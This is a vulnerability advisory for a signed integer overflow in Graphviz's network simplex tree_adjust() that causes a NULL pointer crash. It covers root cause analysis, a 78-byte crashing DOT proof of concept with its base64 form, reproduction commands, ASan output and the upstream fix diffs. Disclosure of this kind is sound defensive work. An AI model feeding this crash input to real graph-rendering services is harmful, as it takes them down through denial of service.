# Graphviz: Integer Overflow in `tree_adjust()` (Network Simplex) leads to NULL Pointer Dereference

- **Advisory ID:** MCSAID-2025-027
- **CVE ID:** [CVE-2025-71491](https://www.cve.org/CVERecord?id=CVE-2025-71491)
- **Reported:** 2025-10-29
- **Published:** 2026-12-22
- **Severity:** Medium (CVSS 5.5 – CVSS:3.1/AV:L/AC:L/PR:N/UI:R/S:U/C:N/I:N/A:H)
- **CVSS 4.0:** 6.8 (CVSS:4.0/AV:L/AC:L/AT:N/PR:N/UI:P/VC:N/VI:N/VA:H/SC:N/SI:N/SA:N)
- **Vulnerability type:** Signed integer overflow leading to NULL pointer dereference and denial of service
- **Current state:** Fix released by vendor in Graphviz 16.1.1
- **Exploitation:** Easy, not seen in the wild
- **Software:** [Graphviz](https://gitlab.com/graphviz/graphviz)
- **CWE:** [CWE-190: Integer Overflow or Wraparound](https://cwe.mitre.org/data/definitions/190.html)
- **Discovered by:** Vlatko Kosturjak of Marlink Cyber

---

## Summary

Graphviz before 16.1.1 contains a signed integer overflow in the network simplex implementation used by the `dot` layout engine. `tree_adjust()` (`lib/common/ns.c`) shifts the rank of every node in a subtree by a delta using plain `int` addition. With an extreme `nodesep` value the addition overflows, which leaves nodes with meaningless positions. Layout continues on this corrupted state, edge routing fails, and `make_flat_adj_edges()` (`lib/dotgen/dotsplines.c`) finally dereferences a NULL pointer.

A 78-byte DOT file is sufficient to crash `dot` and applications that lay out graphs through `libgvc`.

---

## Affected Versions

| Version | Status |
|---------|--------|
| Graphviz < 16.1.1 | Vulnerable |
| git master at commit `730974fb9ac4` (tested) | Vulnerable |
| Graphviz 16.1.1 and later | Fixed |

The CVE record lists all Graphviz versions before 16.1.1 as affected.

---

## Impact

An attacker who can get a crafted DOT file processed by the `dot` layout engine can crash the process. For the `dot` command line tool this aborts the rendering job; for applications that perform layout in-process through `libgvc`, the whole application terminates (denial of service). The observed crash is a read through a NULL pointer. Signed integer overflow is undefined behaviour in C, but no memory corruption was observed for this issue.

---

## Exploitation

Exploitation requires that a victim, or an automated service, lays out an attacker-supplied graph with the `dot` layout engine (the default engine of the `dot` command). No special command-line options, privileges or configuration are needed. The reproducer is 78 bytes long.

Typical exposure points are services and tools that render user-supplied DOT: documentation generators, wiki and issue-tracker plugins, CI pipelines, diagram-as-code tooling and any application that calls `gvLayout()`/`gvLayoutJobs()` from `libgvc` on untrusted input. We are not aware of exploitation in the wild.

---

## Details

### Root cause

Network simplex is used both for rank assignment and for computing x coordinates, where the "rank" of a node is its horizontal position and the minimum length of the auxiliary edges is derived from node sizes and `nodesep`. When two partial spanning trees are merged, all nodes of one tree are shifted by the slack of the connecting edge:

`lib/common/ns.c` ([Graphviz 16.1.0, lines 576–591](https://gitlab.com/graphviz/graphviz/-/blob/16.1.0/lib/common/ns.c#L576-L591)):

```c
static
void tree_adjust(Agnode_t *v, Agnode_t *from, int delta)
{
    Agedge_t *e;
    ND_rank(v) += delta;
    for (int i = 0; (e = ND_tree_in(v).list[i]); i++) {
      Agnode_t *const w = agtail(e);
      if (w != from)
        tree_adjust(w, v, delta);
    }
    for (int i = 0; (e = ND_tree_out(v).list[i]); i++) {
      Agnode_t *const w = aghead(e);
      if (w != from)
        tree_adjust(w, v, delta);
    }
}
```

`ND_rank(v) += delta` is an unchecked `int` addition. The reproducer sets `nodesep=40000000`, which produces edge lengths close to the limits of `int`. The upstream fix commit documents the resulting overflow as reported by UndefinedBehaviorSanitizer:

```
ns.c:580:16: runtime error: signed integer overflow: -2147483540 + -2147483648 cannot be represented in type 'int'
```

After the wrap-around the x coordinates no longer describe a valid layout. Edge routing reports `triangulation failed`, `source point not in any triangle` and `in routesplines, Pshortestpath failed`, and `make_flat_adj_edges()` then dereferences a NULL pointer while handling the flat edge between the two adjacent nodes.

### Proof of Concept

The issue was found by fuzzing the `dot` layout engine. The minimized crashing input (`crash_16.dot`, reported in [#2758](https://gitlab.com/graphviz/graphviz/-/issues/2758)):

```dot
digraph{nodesep=40000000d{rank=same 0[0=0][0=0]edge[0=0headport=n]00->1[0=0]}}
```

The exact bytes of the input can be recreated from the base64 encoding attached to the report:

```bash
base64 -d > crash_16.dot <<'EOF'
ZGlncmFwaHtub2Rlc2VwPTQwMDAwMDAwZHtyYW5rPXNhbWUgMFswPTBdWzA9MF1lZGdlWzA9MGhl
YWRwb3J0PW5dMDAtPjFbMD0wXX19
EOF
```

Command used to reproduce (ASan build of `dot`):

```bash
ASAN_OPTIONS='abort_on_error=1:symbolize=1:detect_leaks=0' LSAN_OPTIONS='detect_leaks=0' /htp/graphviz/graphviz-git/cmd/dot/.libs/dot_static -Kdot -Tdot /htp/graphviz/graphviz/afl/crashes/dedup/min/crash_16.dot
```

### ASan output

The crash is preceded by the routing errors caused by the corrupted coordinates:

```
Warning: syntax ambiguity - badly delimited number '40000000d' in line 1 of /htp/graphviz/graphviz/afl/crashes/dedup/min/crash_16.dot splits into two tokens
Warning: syntax ambiguity - badly delimited number '0h' in line 1 of /htp/graphviz/graphviz/afl/crashes/dedup/min/crash_16.dot splits into two tokens
lib/pathplan/shortest.c:331: triangulation failed
lib/pathplan/shortest.c:180: source point not in any triangle
Error: in routesplines, Pshortestpath failed
lib/pathplan/shortest.c:331: triangulation failed
lib/pathplan/shortest.c:180: source point not in any triangle
Error: in routesplines, Pshortestpath failed
Error: lost 00 1 edge
Error: lost 00 1 edge
AddressSanitizer:DEADLYSIGNAL
=================================================================
==2019136==ERROR: AddressSanitizer: SEGV on unknown address 0x000000000000 (pc 0x58d11683b660 bp 0x7ffc9c411fa0 sp 0x7ffc9c411b50 T0)
==2019136==The signal is caused by a READ memory access.
==2019136==Hint: address points to the zero page.
    #0 0x58d11683b660 in make_flat_adj_edges /htp/graphviz/graphviz-git/lib/dotgen/dotsplines.c:1292
    #1 0x58d11682cf4a in make_flat_edge /htp/graphviz/graphviz-git/lib/dotgen/dotsplines.c:1571
    #2 0x58d11682cf4a in dot_splines_ /htp/graphviz/graphviz-git/lib/dotgen/dotsplines.c:417
    #3 0x58d11683de73 in dot_splines /htp/graphviz/graphviz-git/lib/dotgen/dotsplines.c:485
    #4 0x58d11681d884 in dotLayout /htp/graphviz/graphviz-git/lib/dotgen/dotinit.c:327
    #5 0x58d11681e896 in doDot /htp/graphviz/graphviz-git/lib/dotgen/dotinit.c:449
    #6 0x58d11681e896 in dot_layout /htp/graphviz/graphviz-git/lib/dotgen/dotinit.c:513
    #7 0x58d116952408 in gvLayoutJobs /htp/graphviz/graphviz-git/lib/gvc/gvlayout.c:84
    #8 0x58d11681b834 in main /htp/graphviz/graphviz-git/cmd/dot/dot.c:72
    #9 0x76725de2a1c9 in __libc_start_call_main ../sysdeps/nptl/libc_start_call_main.h:58
    #10 0x76725de2a28a in __libc_start_main_impl ../csu/libc-start.c:360
    #11 0x58d11681b604 in _start (/htp/graphviz/graphviz-git/cmd/dot/.libs/dot_static+0xca604) (BuildId: 5c82ba8b3599aa975efddde03f8b07d16c52fede)

AddressSanitizer can not provide additional info.
SUMMARY: AddressSanitizer: SEGV /htp/graphviz/graphviz-git/lib/dotgen/dotsplines.c:1292 in make_flat_adj_edges
==2019136==ABORTING
```

Build and test platform: Ubuntu 24.04.3, Graphviz git master (commit `730974fb9ac4`), `dot_static` built with `-fsanitize=address`. Line numbers in the sanitizer output refer to that commit and can differ from the release source excerpts shown above.

---

## Mitigations

The fix replaces the addition by a saturating one, using a new helper in `lib/util/overflow.h`:

```diff
--- a/lib/common/ns.c
+++ b/lib/common/ns.c
@@ -577,7 +577,7 @@ static
 void tree_adjust(Agnode_t *v, Agnode_t *from, int delta)
 {
     Agedge_t *e;
-    ND_rank(v) += delta;
+    ND_rank(v) = sadd_saturate(ND_rank(v), delta);
     for (int i = 0; (e = ND_tree_in(v).list[i]); i++) {
       Agnode_t *const w = agtail(e);
       if (w != from)
```

```diff
--- a/lib/util/overflow.h
+++ b/lib/util/overflow.h
@@ -40,6 +40,26 @@ static inline bool sadd_overflow(int a, int b, int *res) {
   return false;
 }
 
+/// add two integers, clamping to lower and upper type bounds
+///
+/// @param a Operand 1
+/// @param b Operand 2
+/// @return The sum `a + b`, or `INT_MAX`/`INT_MIN` on overflow/underflow
+static inline int sadd_saturate(int a, int b) {
+
+  // overflow?
+  if (b > 0 && INT_MAX - b < a) {
+    return INT_MAX;
+  }
+
+  // underflow?
+  if (b < 0 && INT_MIN - b > a) {
+    return INT_MIN;
+  }
+
+  return a + b;
+}
+
 /// add two sizes, checking for overflow
 ///
 /// @param a Operand 1
```

A follow-up commit (`0195c504`) rewrote `tree_adjust()` without recursion; according to its message this re-fixes an earlier upstream issue (#2646) that the saturating change had re-opened.

Both commits are part of Graphviz 16.1.1.

- Upstream fix: [`5160029302f4`](https://gitlab.com/graphviz/graphviz/-/commit/5160029302f410e32d41695fe1476335d1e53067) – common tree_adjust: saturate when overflowing addition in delta calculation
- Upstream fix: [`0195c504daef`](https://gitlab.com/graphviz/graphviz/-/commit/0195c504daefa5d7c2d39f90985554cca01cf1c0) – common tree_adjust: rewrite to avoid recursion
- Released in [Graphviz 16.1.1](https://gitlab.com/graphviz/graphviz/-/releases/16.1.1) (2026-11-08)

---

## Recommendations

- Upgrade to Graphviz 16.1.1 or later, or backport the upstream fix listed above.
- Consider validating numeric layout attributes such as `nodesep`, `ranksep`, `fontsize`, `width` and `height` against sane upper bounds before passing untrusted graphs to Graphviz.
- Do not run unpatched versions of `dot` (or applications embedding `libgvc`) on DOT files from untrusted sources.
- Where untrusted graphs must be rendered (web services, documentation and CI pipelines, wiki or chat integrations), run the layout in a separate, sandboxed and resource-limited process so that a crash or memory corruption cannot affect the calling application.

---

## Timeline

- 2025-10-29 – Vulnerability reported to the Graphviz maintainers (GitLab issue #2758)
- 2026-10-07 – Fixes committed upstream (`51600293`, `0195c504`)
- 2026-10-08 – Issue #2758 closed
- 2026-11-08 – Graphviz 16.1.1 released with the fix
- 2026-12-17 – CVE-2025-71491 published (CNA: VulnCheck)
- 2026-12-22 – Public advisory released

---

## References

- GitLab issue: [#2758 – AddressSanitizer: SEGV lib/dotgen/dotsplines.c:1292 in make_flat_adj_edges](https://gitlab.com/graphviz/graphviz/-/issues/2758)
- Upstream fix: [common tree_adjust: saturate when overflowing addition in delta calculation](https://gitlab.com/graphviz/graphviz/-/commit/5160029302f410e32d41695fe1476335d1e53067)
- Upstream fix: [common tree_adjust: rewrite to avoid recursion](https://gitlab.com/graphviz/graphviz/-/commit/0195c504daefa5d7c2d39f90985554cca01cf1c0)
- Release: [Graphviz 16.1.1](https://gitlab.com/graphviz/graphviz/-/releases/16.1.1)
- CVE record: [CVE-2025-71491](https://www.cve.org/CVERecord?id=CVE-2025-71491)
- VulnCheck advisory: [Graphviz before 16.1.1 Integer Overflow via tree_adjust in Network Simplex](https://www.vulncheck.com/advisories/graphviz-before-16.1.1-integer-overflow-via-tree-adjust-in-network-simplex)
- Marlink Cyber Security Advisory: [MCSAID-2025-027](https://github.com/marlinkcyber/advisories/blob/main/advisories/MCSAID-2025-027-graphviz-integer-overflow-tree-adjust.md)
- Software: [Graphviz](https://gitlab.com/graphviz/graphviz)
